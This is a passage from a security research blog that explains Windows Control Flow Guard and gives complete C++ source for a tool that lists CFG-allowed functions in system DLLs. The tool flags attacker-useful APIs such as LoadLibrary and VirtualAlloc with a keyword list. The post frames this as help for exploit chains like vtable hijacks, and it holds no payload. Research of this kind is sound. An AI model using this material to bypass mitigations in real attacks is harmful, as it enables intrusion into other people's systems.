If the result is `1`, it will be allowed. else, (zero), it will be blocked.

To demonstrate this, I will do the steps in windbg :

<img width="851" height="145" alt="image" src="https://github.com/user-attachments/assets/ca943b06-0aa1-4219-812f-1f4598cd34c3" />

The result is the value `1`, meaning that the function is CFG allowed.

Let's proof it in MS Edge by first finding the offset of `VerifyConsoleIoHandle` to kernel32 :


<img width="762" height="168" alt="image" src="https://github.com/user-attachments/assets/5e10ebaf-9e4f-4b88-84d0-bc35bf468434" />

<img width="579" height="304" alt="image" src="https://github.com/user-attachments/assets/5dcdcd39-e4a7-476e-8a25-539a1791ad38" />

<img width="703" height="564" alt="image" src="https://github.com/user-attachments/assets/8208d93d-e25f-41fd-af43-04b09c582330" />

Which indeed hits the breakpoint and works.

Now, let's try with `kernel32!VirtualAllocStub`

```
0:001> ? (poi(poi(ntdll!LdrSystemDllInitBlock+0xb0) + (kernel32!VirtualAllocStub>> 9) * 8) >> 0xc) & 1
Evaluate expression: 0 = 00000000`00000000
```

<img width="1314" height="283" alt="image" src="https://github.com/user-attachments/assets/08143d63-50f0-4fa1-84ef-8691a22a4042" />

This indicates that it is an invalid function.

While I was studying this, I asked some researchers and they told me the following :

***There is no universal list of CFG allowed functions that anyone can use***

In this chapter, I have done enough research and created a tool that does exactly that. List all the CFG allowed function from all the possible drivers. From win32k.sys to user32.dll. And it is version Independent, meaning that It will show you all the CFG allowed functions in different versions of windows without any issues. While this is not intended for kCFG (it doesn't exactly work the same way since it's preform actions in the kernel rather than user mode), it does a great job to help call functions that are CFG allowed with no issues. The following is a break down of how the binary works and then the code.

Every binary compiled with `/guard:cf` has this table in its **Load Config Directory**. It's literally a list of RVAs (relative addresses) of every function that the compiler saw could be called through a function pointer. When Windows loads the binary, it reads this table and sets the corresponding bits in the CFG bitmap. That's how the bitmap gets populated.

So instead of trying to brute-force the bitmap or guess which functions are valid, we just go straight to the source, parse the gfids table from every loaded module and read exactly which functions are allowed.

The following is a breakdown of what the binary does :

#### Finding the gfids table

Every PE has a Load Config Directory, and inside it there are two fields we care about. `GuardCFFunctionTable` which points to the array of valid call targets, and `GuardCFFunctionCount` which tells us how many entries are in that array.

Each entry is 4 bytes for the RVA, plus a metadata byte. This metadata byte is what makes this interesting because it tells us whether the function is suppressed or not. A value of `0x00` means it's normal, fully callable from anywhere. `0x01` means `FID_SUPPRESSED`, not a valid target so we skip these. And `0x02` means `EXPORT_SUPPRESSED`, only valid within the same module, blocked for cross-module calls.

#### Filtering

Now out of the thousands of gfids entries we get, most of them are internal functions we can't really reach from an exploit. So what we do is filter them down.

First we drop everything with `0x01` because these are suppressed entirely, they're not callable at all. Then we flag everything with `0x02` because these are export suppressed, meaning they only work for same-module calls. For something like a vtable hijack where we're calling cross-module, these are useless to us. What's left with `0x00` are the functions we can actually call from outside the module.
#### Cross-referencing with exports

The thing is, a gfids entry is just an RVA with no name attached to it. So to figure out what function each RVA actually points to, we walk the module's export table and try to match them up. If a gfids RVA matches an exported function, we get the name. If it doesn't match anything, it's some unnamed internal function. Still technically callable, but way harder to use in practice since you'd need to know the exact offset.
#### Finding the interesting ones

Now out of all the named callable functions, we flag the ones that are actually useful from an attacker's perspective. Anything matching patterns like `VirtualAlloc`, `LoadLibrary`, `CreateThread`, `WinExec`, and so on. These are the functions you'd actually want to reach through a corrupted vtable or function pointer.

#### The result

So from ntdll, kernel32, and kernelbase combined, we start with roughly 6,000 gfids entries. After filtering by metadata, only about 1,162 remain as callable. Of those, only 87 are actually exported with names. And out of those 87, only 16 match dangerous API patterns. 8 `LoadLibrary` variants and 8 `Zw` syscall stubs. 

Not to mention that it can find all cfg valid functions for all windows builds whatever they were! Meaning that if you drop the binary, and specify the target driver/file, you will get all possible functions that are allowed to be called by CFG. 

### How does the code actually work though ?

The program defines a list of modules we want to scan and loops through each one, passing it to `ScanModule`. This function checks if the module is already loaded in the process with `GetModuleHandleA`, and if not, maps it from disk using `LoadLibraryExA` with `DONT_RESOLVE_DLL_REFERENCES` so we can parse the PE headers without executing anything. Either way, the module handle gets passed to `EnumModuleCfgTargets`, which is where the actual parsing happens.

```cpp
for (int i = 0; modules[i]; i++)
    ScanModule(modules[i], allEntries);
```

Inside `EnumModuleCfgTargets`, the first thing we do is grab the NT headers and navigate to the Load Config Directory. This is where the gfids table lives.

```cpp
auto nt = GetNtHeaders(hMod);
DWORD lcRva = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_LOAD_CONFIG].VirtualAddress;
auto lc = (PIMAGE_LOAD_CONFIG_DIRECTORY64)((BYTE*)hMod + lcRva);
```

From the Load Config, we read `GuardCFFunctionTable` and `GuardCFFunctionCount`. The entry size isn't always the same because the upper 4 bits of `GuardFlags` encode how many extra metadata bytes each entry has. We extract that with a shift.

```cpp
DWORD count      = (DWORD)lc->GuardCFFunctionCount;
DWORD guardFlags = lc->GuardFlags;
DWORD extraBytes = (guardFlags & IMAGE_GUARD_CF_FUNCTION_TABLE_SIZE_MASK) >> 28;
DWORD entrySize  = 4 + extraBytes;
```

Then we convert the table's VA to an RVA by subtracting the preferred ImageBase, and start walking each entry. Each one is a 4-byte RVA followed by the metadata byte. We check that metadata byte against `GFIDS_SUPPRESSED_MASK` which combines `0x01` (FID_SUPPRESSED) and `0x02` (EXPORT_SUPPRESSED). If either bit is set, we skip it.

```cpp
for (DWORD i = 0; i < count; i++) {
    CfgEntry e   = {};
    e.rva        = *(DWORD*)(table + i * entrySize);
    e.metadata   = (extraBytes > 0) ? *(table + i * entrySize + 4) : 0;

    if (e.metadata & GFIDS_SUPPRESSED_MASK) { suppressed++; continue; }
```

For every entry that survives the filter, we try to resolve its name by looking it up in the export table. `GetExports` builds a map of RVA to function name from the PE's export directory, so we just do a lookup.

```cpp
auto exports = GetExports(hMod);

auto it = exports.find(e.rva);
if (it != exports.end()) {
    e.funcName   = it->second.name;
    e.isExported = true;
}
```

Finally, every callable exported function gets checked against a list of keywords like `VirtualAlloc`, `LoadLibrary`, `CreateThread`, etc. The `IsInteresting` function does a case-insensitive substring match against each keyword.

```cpp
static bool IsInteresting(const std::string& name) {
    std::string lower = name;
    std::transform(lower.begin(), lower.end(), lower.begin(), ::tolower);
    for (int i = 0; g_interestKeywords[i]; i++) {
        std::string kw = g_interestKeywords[i];
        std::transform(kw.begin(), kw.end(), kw.begin(), ::tolower);
        if (lower.find(kw) != std::string::npos) return true;
    }
    return false;
}
```

The output prints every callable exported function grouped by module, with the total counts at the end.

### Result and the code :

Here is how the final look after running the program :

Windows 10 1909 : 

```powershell
C:\Users\admin\Desktop>harness.exe

[ntdll.dll]
  0x00002910 WinSqmStartSqmOptinListener
  0x0007D5E0 LdrQueryImageFileExecutionOptionsEx
  0x000831F0 __misaligned_access
 . . . 

[kernel32.dll]
  0x00010930 BaseSetLastNTError
  0x0001A570 LoadLibraryExW <--
  0x0001D040 LoadLibraryExA <--
  0x0001E380 LoadLibraryW <--
  0x0001EC50 LoadLibraryA <--
  0x0001F460 VerifyConsoleIoHandle
  0x0001F770 SetConsoleMaximumWindowSize
  0x00022D00 UTUnRegister

[kernelbase.dll]
  0x0002DCB0 LoadLibraryExA <--
  0x00030230 LoadLibraryExW <--
  0x00036E20 DeleteFileW
  0x0005EEE0 BasepAdjustObjectAttributesForPrivateNamespace
  0x00061620 GetCurrentProcess
  0x00067BA0 FlushInstructionCache
  0x0006B9F0 LockResource
  0x0006D9E0 DelayLoadFailureHook
  0x000713B0 FreeEnvironmentStringsW
  0x00078720 LoadLibraryA <--
  0x00079750 LoadLibraryW <--
  0x0007E1F0 _amsg_exit
  0x0007FA50 SpecialMBToWC
  0x00080AB0 RegLoadMUIStringA
  0x00080AF0 WerpNotifyUseStringResource
  0x00081230 SetHandleCount
  0x000826A0 CtrlRoutine
  0x000851F0 UnhandledExceptionFilter
  0x000BDE10 DebugBreak

[user32.dll]
  0x0000BD40 SendMessageW
  0x0001A630 UserClientDllInitialize
  0x0001E5B0 ClientThreadSetup
  0x00029A60 SendMessageA
  0x0002D070 WaitForInputIdle
  0x0002D640 SetDebugErrorLevel
  0x0002D650 WINNLSGetIMEHotkey
  0x0002D670 SetMessageQueue
  0x00053A40 DdeDisconnect
  0x00053AE0 DdeDisconnectList
  0x00054A20 UserLpkPSMTextOut
  0x00054C30 UserLpkTabbedTextOut
  0x0007AB80 FindWindowA

[gdi32.dll]
  0x000040E0 Gdi32DllInitialize

[gdi32full.dll]
  0x00022EC0 LpkDrawTextEx
  0x0002E770 LpkPresent
  0x000305D0 NtGdiDxgGenericThunk
  0x0003D210 GdiSupportsFontChangeEvent
  0x000ACF50 LpkPSMTextOut
  0x000ADCB0 LpkTabbedTextOut

[combase.dll]
  0x0000C580 CStdStubBuffer2_Connect
  0x0000C5C0 CStdStubBuffer_Connect
  . . . 

[advapi32.dll]
  0x00017B60 RegEnableReflectionKey
  0x00017B80 FreeEncryptedFileMetadata
  0x0002CF60 MIDL_user_free_Ext

[shell32.dll]
  0x000C8490 OpenAs_RunDLLA
  0x000CD0E0 SHELL32_IsGetKeyboardLayoutPresent
  0x000D2320 SHLoadInProc
  0x000D2AD0 SHELL32_CFillPropertiesTask_CreateInstance
  0x000D30E0 SHELL32_CreateQosRecorder
  0x0010A600 ShellHookProc
  0x0026C240 SHELL32_CTransferConfirmation_CreateInstance

callable:24279 exported:243 interesting:14
```

<img width="653" height="352" alt="image" src="https://github.com/user-attachments/assets/0d3918b9-8abe-4cb6-b7f7-921a2ce27b5a" />

### List of allowed functions for the 26H2 update (you can also find for all the other versions and build. I will only include kernel32, kernelbase and ntdll) :

```powershell
PS C:\Users\admin\Desktop> .\harness.exe

[ntdll.dll]
  0x00002710 LdrQueryImageFileExecutionOptionsEx
  0x0001CEA0 RtlEnterCriticalSection
  0x0001CFA0 RtlLeaveCriticalSection
  0x0001D390 RtlRaiseStatus
  0x00030440 RtlAcquireSRWLockShared
  0x00031240 RtlAllocateHeap
  0x0003AD30 RtlAcquireSRWLockExclusive
  0x0003E550 LdrLoadDll
  0x00076540 TpReleaseWork
  0x00077CB0 TpStartAsyncIoOperation
  0x0007F850 LdrGetProcedureAddress
  0x000BB710 LdrAppxHandleIntegrityFailure
  0x000C2710 TpCallbackUnloadDllOnCompletion
  0x000D27F0 RtlCompareUnicodeString
  0x000E1060 TpPostWork
  0x000FA550 __misaligned_access
  0x00103270 WinSqmStartSqmOptinListener
  0x00108310 WinSqmSetEscalationInfo
  0x0010CA60 RtlCommitDebugInfo
  0x00138FE0 DbgUiRemoteBreakin
  0x00139FE0 RtlSetProcessDebugInformation
  0x0013A330 RtlpQueryProcessDebugInformationRemote
  0x0013A9B0 WerReportExceptionWorker
  0x0013E690 RtlMapSecurityErrorToNtStatus
  0x0014C6D0 RtlUnhandledExceptionFilter
  0x00162B70 LdrHotPatchNotify
  0x00166090 NtdllDefWindowProc_A
  0x001660A0 NtdllDefWindowProc_W
  0x00166150 NtdllDialogWndProc_A
  0x00166160 NtdllDialogWndProc_W
  0x00166480 ZwCallbackReturn
  0x00166700 ZwQueryInformationProcess
  0x00166840 ZwQueryVirtualMemory
  0x001668E0 ZwMapViewOfSection
  0x00166A40 ZwOpenFile
  0x00166AC0 ZwOpenSection
  0x00166B80 ZwQueryAttributesFile
  0x00166D20 ZwCreateSection
  0x00167630 ZwCallEnclave
  0x00167870 ZwContinueEx
  0x00168350 ZwGetCurrentProcessorNumber
  0x00168370 ZwGetCurrentProcessorNumberEx
  0x00169E50 ZwTestAlert
  0x0016A170 RtlInterlockedPopEntrySList
  0x0016AA50 RtlRaiseExceptionForReturnAddressHijack
  0x0016B900 _setjmpex
  0x00175010 RtlAllocateMemoryBlockLookaside
  0x00175140 RtlAllocateMemoryZone
  0x001751A0 RtlFreeMemoryBlockLookaside
  0x00177030 memset

[kernel32.dll]
  0x0000EAD0 BaseSetLastNTError
  0x0003C7B0 LoadLibraryExW <--
  0x0003F620 LoadLibraryW <--
  0x0003F9F0 LoadLibraryExA <--
  0x00042BE0 LoadLibraryA <--
  0x00044A10 VerifyConsoleIoHandle
  0x000586F0 UTUnRegister
  0x00058700 SetConsoleMaximumWindowSize

[kernelbase.dll]
  0x00019530 LoadLibraryExW <--
  0x00065AA0 FreeEnvironmentStringsW
  0x000BA7D0 BasepAdjustObjectAttributesForPrivateNamespace
  0x000C7900 CtrlRoutine
  0x000D4BC0 DeleteFileW
  0x000E5930 LoadLibraryExA <--
  0x000EDDE0 DelayLoadFailureHook
  0x000EF050 LoadLibraryA <--
  0x000EF850 GetTempPathW
  0x000FA410 LockResource
  0x000FCC50 LoadLibraryW <--
  0x0010F8D0 UnhandledExceptionFilter
  0x001116A0 SpecialMBToWC
  0x00113710 DebugBreak
  0x0011E090 GetTempPath2W
  0x0011FD40 _amsg_exit
  0x001254E0 GetCurrentProcess
  0x001259E0 SetHandleCount
  0x00126EB0 _purecall
  0x0012C7F0 WerpNotifyUseStringResource
  0x0013B260 RegLoadMUIStringA
  0x0014E4F0 ProductIdFromPackageFamilyName
  0x00182340 GetMemoryNumaPerformanceInformation

callable:1355 exported:81 interesting:8
```

<img width="1025" height="562" alt="image" src="https://github.com/user-attachments/assets/5de9626d-2015-4f96-acaa-683254dfefb1" />

### Windows 11 22H2 : 

<img width="1148" height="898" alt="image" src="https://github.com/user-attachments/assets/23805950-e615-492e-8a65-daa97054c6bd" />

```powershell
PS C:\Users\n00b\Desktop> .\harness.exe

[ntdll.dll]
  0x0002A150 LdrLoadDll
  0x0007D780 LdrQueryImageFileExecutionOptionsEx
  0x00084220 LdrGetProcedureAddress
  0x00086990 WinSqmIsOptedIn
  0x000890C0 RtlDebugPrintTimes
  0x0009E340 RtlUnhandledExceptionFilter
  0x0009E910 NtdllDefWindowProc_A
  0x0009E920 NtdllDefWindowProc_W
  0x0009E9D0 NtdllDialogWndProc_A
  0x0009E9E0 NtdllDialogWndProc_W
  0x0009ECE0 ZwCallbackReturn
  0x0009EF60 ZwQueryInformationProcess
  0x0009F0A0 ZwQueryVirtualMemory
  0x0009F140 ZwMapViewOfSection
  0x0009F2A0 ZwOpenFile
  0x0009F320 ZwOpenSection
  0x0009F3E0 ZwQueryAttributesFile
  0x0009F580 ZwCreateSection
  0x0009FE50 ZwCallEnclave
  0x000A0090 ZwContinueEx
  0x000A0B70 ZwGetCurrentProcessorNumber
  0x000A0B90 ZwGetCurrentProcessorNumberEx
  0x000A2630 ZwTestAlert
  0x000A29D0 RtlInterlockedPopEntrySList
  0x000A3B70 RtlRaiseExceptionForReturnAddressHijack
  0x000A49E0 _setjmpex
  0x000D64E0 LdrAppxHandleIntegrityFailure
  0x000D8080 DbgUiRemoteBreakin
  0x000E1DA0 RtlCommitDebugInfo
  0x000E2780 RtlSetProcessDebugInformation
  0x000E2EF0 RtlpQueryProcessDebugInformationRemote
  0x000E76B0 WerReportExceptionWorker
  0x000F0E80 RtlMapSecurityErrorToNtStatus
  0x0010EDF0 RtlRaiseStatus
  0x0012F010 RtlAllocateMemoryBlockLookaside
  0x0012F0F0 RtlAllocateMemoryZone
  0x0012F150 RtlFreeMemoryBlockLookaside

[kernel32.dll]
  0x00004D40 BaseSetLastNTError
  0x00014090 LoadLibraryExW <--
  0x00018350 LoadLibraryExA <--
  0x00018EE0 LoadLibraryW <--
  0x000195C0 LoadLibraryA <--
  0x00019980 BaseIsAppcompatInfrastructureDisabledWorker

[kernelbase.dll]
  0x000227E0 LoadLibraryExA <--
  0x00026600 LoadLibraryExW <--
  0x0002D470 DeleteFileW
  0x00049FA0 GetTempPath2W
  0x0004A2F0 GetTempPathW
  0x0006A080 BasepAdjustObjectAttributesForPrivateNamespace
  0x0007E360 DelayLoadFailureHook
  0x00081C80 LoadLibraryW <--
  0x00083410 LoadLibraryA <--
  0x0008A580 FreeResource
  0x00092C80 WerpNotifyUseStringResource
  0x00093D70 LoadAppInitDlls
  0x00093DC0 _amsg_exit
  0x000B8190 _purecall
  0x0010BDD0 DebugBreak
  0x001465F0 CtrlRoutine
  0x0015B5F0 UnhandledExceptionFilter

callable:12983 exported:60 interesting:8
```

Here is the program to be compiled, written in cpp :

```cpp
#include <windows.h>
#include <psapi.h>
#include <stdio.h>
#include <vector>
#include <string>
#include <map>
#include <algorithm>
  
#pragma comment(lib, "psapi.lib")
  
#ifndef IMAGE_GUARD_CF_FUNCTION_TABLE_SIZE_MASK
#define IMAGE_GUARD_CF_FUNCTION_TABLE_SIZE_MASK 0xF0000000
#endif
  
#define GFIDS_FID_SUPPRESSED    0x01
#define GFIDS_EXPORT_SUPPRESSED 0x02
#define GFIDS_SUPPRESSED_MASK   (GFIDS_FID_SUPPRESSED | GFIDS_EXPORT_SUPPRESSED)
  
struct ExportInfo {
    DWORD       rva;
    std::string name;
    WORD        ordinal;
};
  
struct CfgEntry {
    DWORD       rva;
    BYTE        metadata;
    std::string funcName;
    bool        isExported;
    std::string moduleName;
};
  
static PIMAGE_NT_HEADERS GetNtHeaders(HMODULE hMod) {
    auto dos = (PIMAGE_DOS_HEADER)hMod;
    if (dos->e_magic != IMAGE_DOS_SIGNATURE) return nullptr;
    auto nt = (PIMAGE_NT_HEADERS)((BYTE*)hMod + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE) return nullptr;
    return nt;
}
  
static std::map<DWORD, ExportInfo> GetExports(HMODULE hMod) {
    std::map<DWORD, ExportInfo> exports;
    auto nt = GetNtHeaders(hMod);
    if (!nt) return exports;
  
    auto& dir = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT];
    if (!dir.VirtualAddress || !dir.Size) return exports;
  
    auto exp       = (PIMAGE_EXPORT_DIRECTORY)((BYTE*)hMod + dir.VirtualAddress);
    auto names     = (DWORD*)((BYTE*)hMod + exp->AddressOfNames);
    auto ordinals  = (WORD*) ((BYTE*)hMod + exp->AddressOfNameOrdinals);
    auto functions = (DWORD*)((BYTE*)hMod + exp->AddressOfFunctions);
  
    for (DWORD i = 0; i < exp->NumberOfNames; i++) {
        ExportInfo info;
        info.ordinal = ordinals[i];
        info.rva     = functions[info.ordinal];
        info.name    = (const char*)((BYTE*)hMod + names[i]);
        if (info.rva >= dir.VirtualAddress && info.rva < dir.VirtualAddress + dir.Size)
            continue;
        exports[info.rva] = info;
    }
    return exports;
}
  
static void EnumModuleCfgTargets(HMODULE hMod, const char* modName, std::vector<CfgEntry>& out) {
    auto nt = GetNtHeaders(hMod);
    if (!nt) return;
    if (nt->OptionalHeader.NumberOfRvaAndSizes <= IMAGE_DIRECTORY_ENTRY_LOAD_CONFIG) return;
  
    DWORD lcRva = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_LOAD_CONFIG].VirtualAddress;
    if (!lcRva) return;
  
    auto lc = (PIMAGE_LOAD_CONFIG_DIRECTORY64)((BYTE*)hMod + lcRva);
    if (!lc->GuardCFFunctionTable || !lc->GuardCFFunctionCount) return;
  
    DWORD count      = (DWORD)lc->GuardCFFunctionCount;
    DWORD guardFlags = lc->GuardFlags;
    DWORD extraBytes = (guardFlags & IMAGE_GUARD_CF_FUNCTION_TABLE_SIZE_MASK) >> 28;
    DWORD entrySize  = 4 + extraBytes;
  
    ULONGLONG tableRva = lc->GuardCFFunctionTable - nt->OptionalHeader.ImageBase;
    BYTE* table = (BYTE*)hMod + tableRva;
  
    auto exports = GetExports(hMod);
  
    for (DWORD i = 0; i < count; i++) {
        CfgEntry e   = {};
        e.rva        = *(DWORD*)(table + i * entrySize);
        e.metadata   = (extraBytes > 0) ? *(table + i * entrySize + 4) : 0;
        e.moduleName = modName;
  
        if (e.metadata & GFIDS_SUPPRESSED_MASK) continue;
  
        auto it = exports.find(e.rva);
        if (it != exports.end()) {
            e.funcName   = it->second.name;
            e.isExported = true;
        }
  
        out.push_back(e);
    }
}
  
static const char* g_interestKeywords[] = {
    "VirtualAlloc", "VirtualProtect", "LoadLibrary", "GetProcAddress",
    "CreateProcess", "CreateThread", "CreateRemoteThread",
    "WriteProcessMemory", "ReadProcessMemory", "MapViewOfFile",
    "OpenProcess", "OpenThread", "DuplicateHandle",
    "NtAllocateVirtualMemory", "NtProtectVirtualMemory",
    "NtMapViewOfSection", "NtQueueApcThread",
    "WinExec", "ShellExecute", "DeviceIoControl",
    nullptr
};
  
static bool IsInteresting(const std::string& name) {
    std::string lower = name;
    std::transform(lower.begin(), lower.end(), lower.begin(), ::tolower);
    for (int i = 0; g_interestKeywords[i]; i++) {
        std::string kw = g_interestKeywords[i];
        std::transform(kw.begin(), kw.end(), kw.begin(), ::tolower);
        if (lower.find(kw) != std::string::npos) return true;
    }
    return false;
}
  
static void ScanModule(const char* path, std::vector<CfgEntry>& out) {
    const char* baseName = strrchr(path, '\\');
    baseName = baseName ? baseName + 1 : path;
  
    HMODULE hMod = GetModuleHandleA(baseName);
    if (!hMod) {
        hMod = LoadLibraryExA(path, NULL, DONT_RESOLVE_DLL_REFERENCES);
        if (!hMod) return;
        EnumModuleCfgTargets(hMod, baseName, out);
        FreeLibrary(hMod);
    } else {
        EnumModuleCfgTargets(hMod, baseName, out);
    }
}
  
int main() {
    std::vector<CfgEntry> allEntries;
  
    const char* modules[] = {
        "C:\\Windows\\System32\\ntdll.dll",
        "C:\\Windows\\System32\\kernel32.dll",
        "C:\\Windows\\System32\\kernelbase.dll",
        "C:\\Windows\\System32\\user32.dll",
        "C:\\Windows\\System32\\win32u.dll",
        "C:\\Windows\\System32\\gdi32.dll",
        "C:\\Windows\\System32\\gdi32full.dll",
        //"C:\\Windows\\System32\\ucrtbase.dll",
        "C:\\Windows\\System32\\combase.dll",
        "C:\\Windows\\System32\\advapi32.dll",
        "C:\\Windows\\System32\\shell32.dll",
        nullptr
    };
  
    for (int i = 0; modules[i]; i++)
        ScanModule(modules[i], allEntries);
  
    std::string currentMod;
    int exported = 0, interesting = 0;
  
    for (auto& e : allEntries) {
        if (!e.isExported) continue;
        if (e.moduleName != currentMod) {
            currentMod = e.moduleName;
            printf("\n[%s]\n", currentMod.c_str());
        }
        exported++;
        bool hit = IsInteresting(e.funcName);
        if (hit) interesting++;
        printf("  0x%08X %s%s\n", e.rva, e.funcName.c_str(), hit ? " <--" : "");
    }
  
    printf("\ncallable:%zu exported:%d interesting:%d\n", allEntries.size(), exported, interesting);
    return 0;
}
```

## 0x07. Ending

Please let me know if any issues is found in this blog and I will make sure to fix them ASAP. Until then, I will see you next time!
